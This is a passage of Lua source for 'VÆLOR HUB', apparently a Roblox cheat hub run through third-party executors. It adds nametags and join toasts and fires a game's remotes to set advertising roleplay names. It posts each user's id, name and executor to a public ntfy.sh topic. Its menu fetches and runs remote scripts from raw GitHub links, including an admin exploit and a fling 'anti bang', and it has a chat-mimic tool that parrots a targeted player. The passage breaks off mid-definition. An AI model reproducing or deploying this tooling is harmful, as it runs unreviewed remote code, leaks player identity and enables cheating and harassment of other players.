	tag.Text = (rankname == "VIP" and Library.ChampSet[string.lower(player.Name)] and not Library.VipSet[string.lower(player.Name)]) and Library.ChampSet[string.lower(player.Name)].label or ((rankname == "OWNER" and Library.IsCoOwner(player.Name)) and "CO OWNER" or rankname) or "User"
	tag.TextColor3 = Color3.fromRGB(255, 255, 255)
	tag.TextScaled = true
	tag.Font = Enum.Font.FredokaOne
	tag.TextWrapped = true
	tag.Parent = billboard
	local tagConstraint = Instance.new("UITextSizeConstraint")
	tagConstraint.MaxTextSize = 74
	tagConstraint.Parent = tag
	local tagStroke = Instance.new("UIStroke")
	tagStroke.Color = Color3.fromRGB(99, 99, 99)
	tagStroke.Thickness = 1.5
	tagStroke.Parent = tag
	local gradient = Instance.new("UIGradient")
	gradient.Name = "NametagGradient"
	gradient.Rotation = 60
	local rankColor = (isStaffTag or rankname == "VERIFIED" or rankname == "PREMIUM") and Library.GetCardColor(player.Name) or nil
	if rankColor then
		-- OWNER purple / ADMIN cyan / VIP pink (same colors as the Users tab card)
		gradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, rankColor),
			ColorSequenceKeypoint.new(1, rankColor:Lerp(Color3.new(0, 0, 0), 0.35)),
		})
	else
		gradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(200, 200, 200)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(113, 113, 113)),
		})
	end
	gradient.Parent = tag
end

Library.TagHidden = Library.TagHidden or {} -- { OWNER = true, ADMIN = true } = that rank's nametag is hidden

local function applyTag(player)
	local rankName = getRank(player)
	if rankName and Library.TagHidden[rankName] then
		local head = player.Character and player.Character:FindFirstChild("Head")
		local old = head and head:FindFirstChild("HexagonNametag")
		if old then
			old:Destroy()
		end
		return
	end
	if not rankName and player == TagPlayers.LocalPlayer then
		rankName = "User"
	end
	if rankName then
		makeHexagonTag(player, rankName)
	end
end

local function removeAllTags()
	for _, p in ipairs(TagPlayers:GetPlayers()) do
		local head = p.Character and p.Character:FindFirstChild("Head")
		local old = head and head:FindFirstChild("HexagonNametag")
		if old then
			old:Destroy()
		end
	end
end

Library.RefreshTags = function()
	for _, p in ipairs(TagPlayers:GetPlayers()) do
		pcall(applyTag, p)
	end
end

-- Watchdog: tag gayab ho to har 1 second mein wapas laga deta hai
local tagsActive = true
task.spawn(function()
	while tagsActive and not Loader._destroyed do
		for _, p in ipairs(TagPlayers:GetPlayers()) do
			pcall(applyTag, p)
		end
		task.wait(1)
	end
end)

-- instant tag on join / respawn (do not wait for the 1s watchdog)
local tagConns = {}
local function hookTagPlayer(p)
	table.insert(tagConns, p.CharacterAdded:Connect(function()
		for _ = 1, 10 do
			task.wait(0.3)
			pcall(applyTag, p)
		end
	end))
end
for _, p in ipairs(TagPlayers:GetPlayers()) do
	hookTagPlayer(p)
end
table.insert(tagConns, TagPlayers.PlayerAdded:Connect(hookTagPlayer))

Loader:AddCleanup(function()
	tagsActive = false
	for _, c in ipairs(tagConns) do
		c:Disconnect()
	end
	removeAllTags()
end)
end

-- AUTO RP Name + Bio + Red Fade (Brookhaven) ----------------------------------
-- Moved up + retry: pehle ye file ke end mein tha aur remote ka sirf 10s wait karta tha,
-- isliye slow load wale users ke head pe VÆLOR HUB name/bio set nahi hota tha.
task.spawn(function()
	if game.PlaceId ~= 4924922222 then return end -- sirf Brookhaven

	local RP_NAME = "❄️...ᴠÆʟᴏʀ ʜᴜʙ...❄️"
	local RP_BIO = "☃️...20+ ꜱᴄʀɪᴘᴛꜱ | ᴍᴜꜱɪᴄ, ᴘʀᴏᴘꜱ, ᴇᴍᴏᴛᴇꜱ & ᴍᴏʀᴇ...☃️"

	local RS = game:GetService("ReplicatedStorage")
	local RE
	for _ = 1, 90 do -- up to ~90 seconds for the game to finish loading
		RE = RS:FindFirstChild("RE")
		if RE and RE:FindFirstChild("1RPNam1eTex1t") and RE:FindFirstChild("1RPNam1eColo1r") then
			break
		end
		RE = nil
		task.wait(1)
	end
	if not RE then
		pcall(function()
			Loader:Log("RP name remote not found (game may have renamed it)", "Warning")
		end)
		return
	end

	local function setRP()
		pcall(function()
			RE["1RPNam1eTex1t"]:FireServer("RolePlayName", RP_NAME)
			RE["1RPNam1eTex1t"]:FireServer("RolePlayBio", RP_BIO)
		end)
	end
	setRP()

	local rpActive = true
	Loader:AddCleanup(function()
		rpActive = false
	end)

	local purple = Color3.fromHex("#A5E8FF")     -- ice blue (light)
	local darkPurple = Color3.fromHex("#299BFF") -- bright blue (mid)
	local black = Color3.fromHex("#082B66")      -- deep navy (dark)
	local t0 = os.clock()
	local retried = false -- name/bio sirf ek extra baar set hoga (20s baad)
	local startedAt = os.clock()

	while rpActive and not Loader._destroyed do
		-- #A5E8FF -> #299BFF -> #082B66 -> #299BFF -> #A5E8FF, slow smooth loop (~14s per cycle)
		local a = (1 - math.cos((os.clock() - t0) * 0.45)) / 2 -- 0..1..0
		-- smoothstep so the colour glides instead of changing at a constant speed
		local function ease(x) return x * x * (3 - 2 * x) end
		local color
		if a < 0.5 then
			color = purple:Lerp(darkPurple, ease(a * 2))
		else
			color = darkPurple:Lerp(black, ease((a - 0.5) * 2))
		end
		pcall(function()
			RE["1RPNam1eColo1r"]:FireServer("PickingRPNameColor", color)
			RE["1RPNam1eColo1r"]:FireServer("PickingRPBioColor", color)
		end)
		-- 20 second baad name/bio ek hi baar dobara set (phir nahi)
		if not retried and os.clock() - startedAt >= 20 then
			retried = true
			setRP()
		end
		task.wait(0.4)
	end
end)

--==================================================================================================
-- JOIN NOTICE: top-right toast when another VÆLOR HUB user joins your server
-- [avatar]  DisplayName / HAS JOINED   + a line at the bottom colored by title:
--   OWNER / ADMIN = RGB cycle   |   VIP = hot pink   |   everyone else (VÆLOR USER) = silver
--==================================================================================================
do
	local TweenService = game:GetService("TweenService")
	local RunService = game:GetService("RunService")
	local DURATION = 5 -- seconds a toast stays on screen
	local MAX_TOASTS = 4 -- oldest one is removed when more arrive
	local RESEEN = 600 -- same user does not trigger a second toast within this many seconds

	local SILVER = Color3.fromRGB(192, 192, 200)
	local HOT_PINK = Color3.fromRGB(255, 105, 180)
	local RED, GREEN, BLUE = Color3.fromRGB(255, 0, 0), Color3.fromRGB(0, 255, 0), Color3.fromRGB(0, 0, 255)
	local function cycle(t)
		t = t % 1
		if t < 1 / 3 then
			return RED:Lerp(GREEN, t * 3)
		elseif t < 2 / 3 then
			return GREEN:Lerp(BLUE, (t - 1 / 3) * 3)
		end
		return BLUE:Lerp(RED, (t - 2 / 3) * 3)
	end

	local gui, holder
	local toasts, lastShown, counter = {}, {}, 0

	local function ensureGui()
		if gui and gui.Parent then
			return
		end
		gui = Instance.new("ScreenGui")
		gui.Name = "VaelorJoinNotices"
		gui.IgnoreGuiInset = true
		gui.ResetOnSpawn = false
		gui.DisplayOrder = 2000000
		gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		local parent
		local okH, hui = pcall(function() return gethui() end)
		if okH and typeof(hui) == "Instance" then
			parent = hui
		else
			local okC, core = pcall(function() return game:GetService("CoreGui") end)
			parent = okC and core or game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui")
		end
		gui.Parent = parent

		holder = Instance.new("Frame")
		holder.AnchorPoint = Vector2.new(1, 0)
		holder.Position = UDim2.new(1, -10, 0, 56)
		holder.Size = UDim2.new(0, 260, 1, -80)
		holder.BackgroundTransparency = 1
		holder.Parent = gui
		local layout = Instance.new("UIListLayout")
		layout.SortOrder = Enum.SortOrder.LayoutOrder
		layout.HorizontalAlignment = Enum.HorizontalAlignment.Right
		layout.Padding = UDim.new(0, 6)
		layout.Parent = holder
	end

	local function removeToast(wrap)
		for i, w in ipairs(toasts) do
			if w == wrap then
				table.remove(toasts, i)
				break
			end
		end
		if wrap.Parent then
			wrap:Destroy()
		end
	end

	function Library.ShowJoinNotice(info)
		local uid = tonumber(info and info.uid)
		if not uid then
			return
		end
		local now = os.time()
		if lastShown[uid] and now - lastShown[uid] < RESEEN then
			return
		end
		lastShown[uid] = now
		ensureGui()

		local rank = Library.GetCardTitle(info.name)
		local isRGB = rank == "OWNER" or rank == "ADMIN"
		local lineColor = isRGB and RED or ((rank == "VIP" and not Library.ChampSet[string.lower(tostring(info.name))]) and HOT_PINK or Library.GetCardColor(info.name) or SILVER)

		while #toasts >= MAX_TOASTS do
			removeToast(toasts[1])
		end

		counter += 1
		local wrap = Instance.new("Frame")
		wrap.Size = UDim2.new(0, 250, 0, 60)
		wrap.BackgroundTransparency = 1
		wrap.LayoutOrder = -counter -- newest on top
		wrap.Parent = holder
		table.insert(toasts, wrap)

		local card = Instance.new("Frame")
		card.Size = UDim2.fromScale(1, 1)
		card.Position = UDim2.new(1.3, 0, 0, 0)
		card.BackgroundColor3 = Color3.fromRGB(16, 16, 18)
		card.BackgroundTransparency = 0.08
		card.BorderSizePixel = 0
		card.Parent = wrap
		local cardCorner = Instance.new("UICorner")
		cardCorner.CornerRadius = UDim.new(0, 12)
		cardCorner.Parent = card
		local cardStroke = Instance.new("UIStroke")
		cardStroke.Color = Color3.fromRGB(255, 255, 255)
		cardStroke.Transparency = 0.9
		cardStroke.Parent = card

		local avatar = Instance.new("ImageLabel")
		avatar.Position = UDim2.new(0, 10, 0, 8)
		avatar.Size = UDim2.fromOffset(38, 38)
		avatar.BackgroundColor3 = Color3.fromRGB(34, 34, 38)
		avatar.BorderSizePixel = 0
		avatar.Image = "rbxthumb://type=AvatarHeadShot&id=" .. uid .. "&w=150&h=150"
		avatar.Parent = card
		local avatarCorner = Instance.new("UICorner")
		avatarCorner.CornerRadius = UDim.new(1, 0)
		avatarCorner.Parent = avatar
		local avatarStroke = Instance.new("UIStroke")
		avatarStroke.Color = lineColor
		avatarStroke.Thickness = 2
		avatarStroke.Parent = avatar

		local nameLabel = Instance.new("TextLabel")
		nameLabel.BackgroundTransparency = 1
		nameLabel.Position = UDim2.new(0, 58, 0, 9)
		nameLabel.Size = UDim2.new(1, -66, 0, 20)
		nameLabel.Font = Enum.Font.GothamBold
		nameLabel.TextSize = 15
		nameLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
		nameLabel.TextXAlignment = Enum.TextXAlignment.Left
		nameLabel.TextTruncate = Enum.TextTruncate.AtEnd
		nameLabel.Text = tostring(info.display or info.name or "?")
		nameLabel.Parent = card

		local joinedLabel = Instance.new("TextLabel")
		joinedLabel.BackgroundTransparency = 1
		joinedLabel.Position = UDim2.new(0, 58, 0, 29)
		joinedLabel.Size = UDim2.new(1, -66, 0, 16)
		joinedLabel.Font = Enum.Font.GothamMedium
		joinedLabel.TextSize = 12
		joinedLabel.TextColor3 = Color3.fromRGB(176, 176, 182)
		joinedLabel.TextXAlignment = Enum.TextXAlignment.Left
		joinedLabel.Text = "HAS JOINED"
		joinedLabel.Parent = card

		-- the line (also a countdown: it shrinks until the toast disappears)
		local line = Instance.new("Frame")
		line.Position = UDim2.new(0, 10, 1, -7)
		line.Size = UDim2.new(1, -20, 0, 3)
		line.BackgroundColor3 = lineColor
		line.BorderSizePixel = 0
		line.Parent = card
		local lineCorner = Instance.new("UICorner")
		lineCorner.CornerRadius = UDim.new(1, 0)
		lineCorner.Parent = line

		if isRGB then
			local conn
			conn = RunService.Heartbeat:Connect(function()
				if not wrap.Parent then
					conn:Disconnect()
					return
				end
				local c = cycle(os.clock() / 3)
				line.BackgroundColor3 = c
				avatarStroke.Color = c
			end)
		end

		TweenService:Create(card, TweenInfo.new(0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out), { Position = UDim2.new(0, 0, 0, 0) }):Play()
		TweenService:Create(line, TweenInfo.new(DURATION, Enum.EasingStyle.Linear), { Size = UDim2.new(0, 0, 0, 3) }):Play()

		task.delay(DURATION, function()
			if not wrap.Parent then
				return
			end
			local out = TweenService:Create(card, TweenInfo.new(0.3, Enum.EasingStyle.Quad, Enum.EasingDirection.In), { Position = UDim2.new(1.3, 0, 0, 0) })
			out:Play()
			out.Completed:Wait()
			removeToast(wrap)
		end)
	end

	Loader:AddCleanup(function()
		if gui then
			gui:Destroy()
		end
	end)
end

--==================================================================================================
-- HUB USERS IN THIS SERVER: only people running VÆLOR HUB in your Roblox server get a card
-- How: every hub user posts a small "I'm here" beacon (user id, username, display name) to a
-- public topic on ntfy.sh that is named after the server (JobId), and reads the beacons of that
-- same topic. No server of your own is needed.
--==================================================================================================
local HUB_BASE_URL = "https://ntfy.sh/"
local HUB_TOPIC = "vaelor-hub-" .. ((game.JobId ~= "" and game.JobId) or tostring(game.PlaceId))
local HUB_HEARTBEAT = 30 -- seconds between "I'm here" beacons
local HUB_POLL = 30 -- seconds between checks (slower = no ntfy 429)
local HUB_TTL = 75 -- a user disappears if no beacon arrived for this long
local MAX_HUB_CARDS = 40

local httpRequest = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)
local HubCards, HubCount, hubActive = {}, 0, true

Users:CreateSection({ Text = "VÆLOR Users In This Server" })
local HubStat = Users:CreateStat({ Name = "VÆLOR users in server", Value = "Connecting..." })

local function refreshHubStat()
	HubStat:SetValue(tostring(HubCount + 1), InfoTheme.Success) -- +1 = you
end

local function hubPublish(kind)
	if not httpRequest then
		return false
	end
	-- [fix] while ntfy rate-limits us, do not fire the beacon (the loop retries in a few seconds)
	if kind == "here" and os.clock() < getgenv().__VAELOR_NTFY.pauseUntil then
		return false
	end
	local ok, res = pcall(httpRequest, {
		Url = HUB_BASE_URL .. HUB_TOPIC,
		Method = "POST",
		Headers = { ["Content-Type"] = "text/plain" },
		Body = InfoHttp:JSONEncode({
			k = kind,
			uid = LocalPlayer.UserId,
			name = LocalPlayer.Name,
			display = LocalPlayer.DisplayName,
			ex = Library.GetExecutorName(),
		}),
	})
	if ok and type(res) == "table" then
		local code = tonumber(res.StatusCode) or 200
		if code == 429 then
			getgenv().__VAELOR_NTFY.pauseUntil = math.max(getgenv().__VAELOR_NTFY.pauseUntil, os.clock() + 20)
			return false
		end
		return code >= 200 and code < 300
	end
	return false
end

local function addHubUser(info)
	local uid = info.uid
	if HubCards[uid] or HubCount >= MAX_HUB_CARDS then
		return
	end
	local card = Users:CreateUserCard({
		Title = Library.GetDisplayTitle(info.name),
		Color = Library.GetCardColor(info.name),
		Sort = ({ OWNER = 0, ADMIN = 500, VIP = 700, VERIFIED = 800, PREMIUM = 900 })[Library.GetCardTitle(info.name)] or 1000,
		DisplayName = info.display,
		Executor = info.executor,
		Username = info.name,
		Image = "rbxthumb://type=AvatarHeadShot&id=" .. uid .. "&w=150&h=150",
	})
	if card then
		pcall(function()
			card.seenTime = info.time or 0
			card.seenAt = os.clock()
		end)
		HubCards[uid] = card
		HubCount += 1
	end
end

local function removeHubUser(uid)
	local card = HubCards[uid]
	if card then
		card.Remove()
		HubCards[uid] = nil
		HubCount -= 1
	end
end

local function hubPoll()
	if os.clock() < getgenv().__VAELOR_NTFY.pauseUntil then return end
	local ok, res = pcall(httpRequest, {
		Url = HUB_BASE_URL .. HUB_TOPIC .. "/json?poll=1&since=150s",
		Method = "GET",
	})
	if ok and type(res) == "table" and tonumber(res.StatusCode) == 429 then
		getgenv().__VAELOR_NTFY.pauseUntil = os.clock() + 20
		return
	end
	if not ok or type(res) ~= "table" or type(res.Body) ~= "string" then
		HubStat:SetValue("Offline (request failed)", InfoTheme.Warning)
		return
	end

	local latest, ref = {}, 0
	for line in string.gmatch(res.Body, "[^\r\n]+") do
		local okLine, event = pcall(InfoHttp.JSONDecode, InfoHttp, line)
		if okLine and type(event) == "table" and event.event == "message" and type(event.message) == "string" then
			local okMsg, data = pcall(InfoHttp.JSONDecode, InfoHttp, event.message)
			local t = tonumber(event.time) or 0
			local uid = okMsg and type(data) == "table" and tonumber(data.uid)
			if uid and (data.k == "here" or data.k == "bye") then
				ref = math.max(ref, t)
				local prev = latest[uid]
				if not prev or t > prev.time or (t == prev.time and data.k == "bye") then
					latest[uid] = {
						uid = uid,
						kind = data.k,
						time = t,
						name = string.sub(tostring(data.name or "?"), 1, 30),
						display = string.sub(tostring(data.display or data.name or "?"), 1, 40),
						executor = string.sub(tostring(data.ex or "Unknown"), 1, 30),
					}
				end
			end
		end
	end

	-- [fix] a card is only removed on an explicit "bye" or when NO newer beacon was seen for 150s of
	-- real time (before: 75s measured against other users' timestamps, so one or two lost beacons
	-- made active users vanish). New users still need a fresh beacon (HUB_TTL) to get a card.
	local present = {}
	local nowT = os.clock()
	for uid, info in pairs(latest) do
		if uid ~= LocalPlayer.UserId and info.kind == "here" then
			local card = HubCards[uid]
			if card then
				if info.time > (card.seenTime or 0) then
					card.seenTime = info.time
					card.seenAt = nowT
				end
				if nowT - (card.seenAt or nowT) <= 150 then
					present[uid] = info
				end
			elseif ref - info.time <= HUB_TTL then
				present[uid] = info
			end
		end
	end
	for uid, card in pairs(HubCards) do
		if not present[uid] then
			local info = latest[uid]
			if (info and info.kind == "bye") or (nowT - (card.seenAt or nowT) > 150) then
				removeHubUser(uid)
			end
		end
	end
	local added = 0
	for uid, info in pairs(present) do
		if not HubCards[uid] then
			addHubUser(info)
			if Library._hubPolled and HubCards[uid] and Library.ShowJoinNotice then
				pcall(Library.ShowJoinNotice, info) -- only for people who join AFTER you (not the ones already here)
			end
			added += 1
			if added % 5 == 0 then
				task.wait() -- spread card creation over frames (no lag spike)
			end
		end
	end
	Library._hubPolled = true
	refreshHubStat()
end

task.spawn(function()
	if not httpRequest then
		HubStat:SetValue("Offline (executor has no HTTP)", InfoTheme.Warning)
		return
	end
	hubPublish("here")
	local sinceBeacon, sincePoll = 0, HUB_POLL
	while hubActive and not Loader._destroyed do
		if sincePoll >= HUB_POLL then
			sincePoll = 0
			pcall(hubPoll)
		end
		if sinceBeacon >= HUB_HEARTBEAT then
			sinceBeacon = 0
			if not hubPublish("here") then
				sinceBeacon = HUB_HEARTBEAT - 6 -- [fix] beacon failed / rate-limited: retry in ~6s
			end
		end
		task.wait(1)
		sinceBeacon += 1
		sincePoll += 1
	end
end)

Loader:AddCleanup(function()
	hubActive = false
	task.spawn(hubPublish, "bye")
end)

-- Notification when the OWNER or an ADMIN joins your server
do
	local rankJoinConn = InfoPlayers.PlayerAdded:Connect(function(player)
		if player == LocalPlayer then
			return
		end
		local rank = Library.GetCardTitle(player.Name)
		if rank == "OWNER" or rank == "ADMIN" then
			Loader:Notify({
				Title = (Library.GetStaffLabel(player.Name) or rank) .. " JOINED THE SERVER",
				Content = player.DisplayName .. " (@" .. player.Name .. ")",
				Type = "Info",
				Duration = 6,
			})
		end
	end)
	Loader:AddCleanup(function()
		rankJoinConn:Disconnect()
	end)
end

--==================================================================================================
-- Universal tabs (appear in any game)
--==================================================================================================
-- Effects tab is created here so it sits right BEFORE Universal (its content is added further below)
Loader:CreateTab("Effects")

local Universal = Loader:CreateTab("Universal", { Search = true })

Universal:CreateLabel({ Text = "Scripts available in any game" })

Universal:CreateScript({
	Name = "VÆLOR EMOTE PANEL",
	Description = "Play any emote instantly from a searchable panel",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-EMOTE-PANEL/main/V%C3%86LOR%20EMOTE%20PANEL%20BY%20N0T_Z0RO100")
	end,
})

Universal:CreateScript({
	Name = "VÆLOR SHIFT LOCK",
	Description = "Lightweight Roblox Shift Lock script with smooth camera control",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-SHIFT-LOCK/main/V%C3%86LOR%20SHIFT%20LOCKKKK")
	end,
})

Universal:CreateScript({
	Name = "VÆLOR ANTI BANG",
	Description = "360° ANTI BANG, Anyone banging the user will get flinged",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-ANTI-BANG/main/V%C3%86LOR%20360%C2%B0%20ANTI%20BANG")
	end,
})

Universal:CreateScript({
	Name = "VÆLOR CHAT MIMIC",
	Description = "Mimic's the chat of that player you trageted",
	Callback = function()
		local Players = game:GetService("Players")
		local UIS = game:GetService("UserInputService")
		local TCS = game:GetService("TextChatService")
		local me = Players.LocalPlayer
		local host = (gethui and gethui()) or game:GetService("CoreGui")
		pcall(function()
			if host:FindFirstChild("VAELOR_ChatMimic") then host.VAELOR_ChatMimic:Destroy() end
		end)

		local sg = Instance.new("ScreenGui")
		sg.Name = "VAELOR_ChatMimic"
		sg.ResetOnSpawn = false
		sg.Parent = host

		local fr = Instance.new("Frame")
		fr.Size = UDim2.fromOffset(240, 118)
		fr.Position = UDim2.new(0.5, -120, 0.3, 0)
		fr.BackgroundColor3 = Color3.fromRGB(23, 16, 30)
		fr.BorderSizePixel = 0
		fr.Active = true
		fr.Draggable = true
		fr.Parent = sg
		Instance.new("UICorner", fr).CornerRadius = UDim.new(0, 8)

		local title = Instance.new("TextLabel")
		title.Size = UDim2.new(1, -30, 0, 26)
		title.Position = UDim2.fromOffset(10, 0)
		title.BackgroundTransparency = 1
		title.Text = "VÆLOR CHAT MIMIC"
		title.TextColor3 = Color3.fromRGB(190, 130, 255)
		title.Font = Enum.Font.GothamBold
		title.TextSize = 13
		title.TextXAlignment = Enum.TextXAlignment.Left
		title.Parent = fr

		local close = Instance.new("TextButton")
		close.Size = UDim2.fromOffset(22, 22)
		close.Position = UDim2.new(1, -26, 0, 3)
		close.BackgroundTransparency = 1
		close.Text = "X"
		close.TextColor3 = Color3.fromRGB(255, 255, 255)
		close.Font = Enum.Font.GothamBold
		close.TextSize = 13
		close.Parent = fr

		local box = Instance.new("TextBox")
		box.Size = UDim2.new(1, -20, 0, 30)
		box.Position = UDim2.fromOffset(10, 32)
		box.BackgroundColor3 = Color3.fromRGB(38, 26, 50)
		box.BorderSizePixel = 0
		box.PlaceholderText = "Target username / display name"
		box.Text = ""
		box.TextColor3 = Color3.fromRGB(255, 255, 255)
		box.PlaceholderColor3 = Color3.fromRGB(150, 130, 170)
		box.Font = Enum.Font.Gotham
		box.TextSize = 13
		box.ClearTextOnFocus = false
		box.Parent = fr
		Instance.new("UICorner", box).CornerRadius = UDim.new(0, 6)

		local btn = Instance.new("TextButton")
		btn.Size = UDim2.new(1, -20, 0, 32)
		btn.Position = UDim2.fromOffset(10, 72)
		btn.BackgroundColor3 = Color3.fromRGB(150, 70, 235)
		btn.BorderSizePixel = 0
		btn.Text = "START MIMIC"
		btn.TextColor3 = Color3.fromRGB(255, 255, 255)
		btn.Font = Enum.Font.GothamBold
		btn.TextSize = 13
		btn.Parent = fr
		Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 6)

		local conns, target = {}, nil
		local lastMsg, lastAt = "", 0

		local function findTarget(q)
			q = string.lower(q or "")
			if q == "" then return nil end
			local partial
			for _, pl in ipairs(Players:GetPlayers()) do
				if pl ~= me then
					local n, d = string.lower(pl.Name), string.lower(pl.DisplayName)
					if n == q or d == q then return pl end
					if not partial and (string.find(n, q, 1, true) == 1 or string.find(d, q, 1, true) == 1) then
						partial = pl
					end
				end
			end
			return partial
		end

		local function mimic(text)
			if type(text) ~= "string" or text == "" then return end
			-- Chatted + MessageReceived can both fire: ignore the duplicate
			if text == lastMsg and os.clock() - lastAt < 1.5 then return end
			lastMsg, lastAt = text, os.clock()
			Library.SendChat(text)
		end

		local function stop()
			for _, c in ipairs(conns) do pcall(function() c:Disconnect() end) end
			table.clear(conns)
			target = nil
			btn.Text = "START MIMIC"
			btn.BackgroundColor3 = Color3.fromRGB(150, 70, 235)
		end

		btn.MouseButton1Click:Connect(function()
			if target then stop() return end
			local pl = findTarget(box.Text)
			if not pl then
				box.Text = ""
				box.PlaceholderText = "Player not found!"
				return
			end
			target = pl
			btn.Text = "STOP (" .. pl.Name .. ")"
			btn.BackgroundColor3 = Color3.fromRGB(200, 50, 70)
			table.insert(conns, pl.Chatted:Connect(mimic))
			pcall(function()
				table.insert(conns, TCS.MessageReceived:Connect(function(m)
					if m.TextSource and m.TextSource.UserId == pl.UserId then
						mimic(m.Text)
					end
				end))
			end)
			table.insert(conns, Players.PlayerRemoving:Connect(function(who)
				if who == pl then stop() end
			end))
		end)

		close.MouseButton1Click:Connect(function()
			stop()
			sg:Destroy()
		end)
	end,
})

Universal:CreateScript({
	Name = "VÆLOR UGC ANIMATION",
	Description = "Use UGC animation packs on your character in any game",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-EMOTE-PANEL-V2/main/V%C3%86LOR%20EMOTE%20PANEL%20V2")
	end,
})

Universal:CreateScript({
	Name = "INFINITE YIELD",
	Description = "Powerful Roblox admin script packed with useful commands",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source")
	end,
})

Universal:CreateScript({
	Name = "VÆLOR Fly Ui",
	Description = "Fly anywhere with a simple on-screen control panel",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-FLY-UI/main/V%C3%86LOR%20FLY%20UI")
	end,
})

--==================================================================================================
-- EFFECTS TAB (JJK / Naruto style visuals) — hub tab for everyone + copy in the ADMIN PANEL; client-side only
--==================================================================================================
do
	local Players = game:GetService("Players")
	local Lighting = game:GetService("Lighting")
	local RunService = game:GetService("RunService")
	local TweenService = game:GetService("TweenService")
	local Debris = game:GetService("Debris")
	local lp = Players.LocalPlayer

	-- Effects tab for EVERY hub user (Loader = hub window). Each FX:CreateXxx(...) call builds the control
	-- in the hub AND is recorded, so the ADMIN PANEL (OWNER / ADMIN only) can replay the same controls
	-- into its own "Effects" tab through Library.BuildEffectsTab(tab).
	local fxTab = Loader:CreateTab("Effects")
	local fxCalls = {}
	local fxViews = {} -- control name -> list of toggle/dropdown objects (hub copy + admin copy)
	local function rememberView(args, obj)
		local cfg = args[1]
		if obj and type(cfg) == "table" and cfg.Name then
			fxViews[cfg.Name] = fxViews[cfg.Name] or {}
			table.insert(fxViews[cfg.Name], obj)
		end
	end
	local function setView(name, value) -- moves the switch / dropdown on screen without firing its callback
		for _, o in ipairs(fxViews[name] or {}) do
			pcall(function() o:SetValue(value, true) end)
		end
	end
	-- Effect Time (10-100 s): how long the effects last. State effects switch themselves off after it.
	local effectSeconds = 15
	local selfTimers = {}
	local function autoOff(group, fn)
		selfTimers[group] = (selfTimers[group] or 0) + 1
		local mine = selfTimers[group]
		task.delay(effectSeconds, function()
			if selfTimers[group] == mine then pcall(fn) end
		end)
	end
	local function cancelAuto(group)
		selfTimers[group] = (selfTimers[group] or 0) + 1
	end
	local FX = setmetatable({}, {
		__index = function(_, method)
			return function(_, ...)
				local args = table.pack(...)
				table.insert(fxCalls, { method = method, args = args })
				local obj = fxTab[method](fxTab, ...)
				rememberView(args, obj)
				return obj
			end
		end,
	})
	Library.BuildEffectsTab = function(tab)
		for _, call in ipairs(fxCalls) do
			local ok, err = pcall(function()
				local args = table.pack(table.unpack(call.args, 1, call.args.n))
				local cfg = args[1]
				if type(cfg) == "table" and cfg.Flag then
					-- copy without Flag so the hub tab and the admin copy don't share one saved setting
					local copy = {}
					for k, v in pairs(cfg) do copy[k] = v end
					copy.Flag = nil
					args[1] = copy
				end
				rememberView(args, tab[call.method](tab, table.unpack(args, 1, args.n)))
			end)
			if not ok then warn("[FX] could not build " .. tostring(call.method) .. ": " .. tostring(err)) end
		end
	end

	local fxFolder = Instance.new("Folder")
	fxFolder.Name = "VAELOR_FX"
	fxFolder.Parent = workspace
	Loader:AddCleanup(fxFolder)

	-- Helpers ----------------------------------------------------------------------------------
	local function root()
		local c = lp.Character
		return c and c:FindFirstChild("HumanoidRootPart")
	end

	local function tween(inst, t, props, style)
		local tw = TweenService:Create(inst, TweenInfo.new(t, style or Enum.EasingStyle.Quad), props)
		tw:Play()
		return tw
	end

	local function newPart(props)
		local p = Instance.new("Part")
		p.Anchored = true
		p.CanCollide = false
		p.CanQuery = false
		p.CanTouch = false
		p.CastShadow = false
		p.Material = Enum.Material.Neon
		p.TopSurface = Enum.SurfaceType.Smooth
		p.BottomSurface = Enum.SurfaceType.Smooth
		for k, v in pairs(props) do
			p[k] = v
		end
		p.Parent = fxFolder
		return p
	end

	local function notify(title, text, kind)
		Loader:Notify({ Title = title, Content = text, Type = kind or "Info", Duration = 3 })
	end

	-- Calls update(t, dt) every frame for `duration` seconds, then cleanup(). Errors are reported, not hidden.
	local fxGen = 0 -- "Stop Effects" bumps this: every running runFx effect then ends and cleans up
	local function runFx(duration, update, cleanup)
		local t = 0
		local gen = fxGen
		local conn
		local function finish()
			if conn then
				conn:Disconnect()
				conn = nil
			end
			if cleanup then
				local ok, err = pcall(cleanup)
				if not ok then warn("[FX] cleanup error: " .. tostring(err)) end
			end
		end
		conn = RunService.Heartbeat:Connect(function(dt)
			if not conn then return end
			t += dt
			if t >= duration or gen ~= fxGen then
				finish()
				return
			end
			local ok, err = pcall(update, t, dt)
			if not ok then
				warn("[FX] error: " .. tostring(err))
				pcall(function() Loader:Log("FX error: " .. tostring(err), "Error") end)
				finish()
			end
		end)
	end

	local function fadeOut(part, t)
		if not part or not part.Parent then return end
		tween(part, t, { Transparency = 1 })
		Debris:AddItem(part, t + 0.1)
	end

	-- Sounds -----------------------------------------------------------------------------------
	-- Built-in Roblox sounds (work in every game). To use your own, replace any value with "rbxassetid://ID".
	local SoundService = game:GetService("SoundService")
	local SOUNDS = {
		boom = "rbxasset://sounds/impact_explosion_03.mp3",
		bass = "rbxasset://sounds/bass.mp3",
		whoosh = "rbxasset://sounds/Rocket whoosh 01.wav",
		shot = "rbxasset://sounds/Rocket shot.wav",
		slash = "rbxasset://sounds/swordslash.wav",
		unsheath = "rbxasset://sounds/unsheath.wav",
		snap = "rbxasset://sounds/snap.mp3",
		ping = "rbxasset://sounds/electronicpingshort.wav",
		victory = "rbxasset://sounds/victory.wav",
		button = "rbxasset://sounds/button.wav",
	}
	local soundOn = true
	local soundVolume = 1
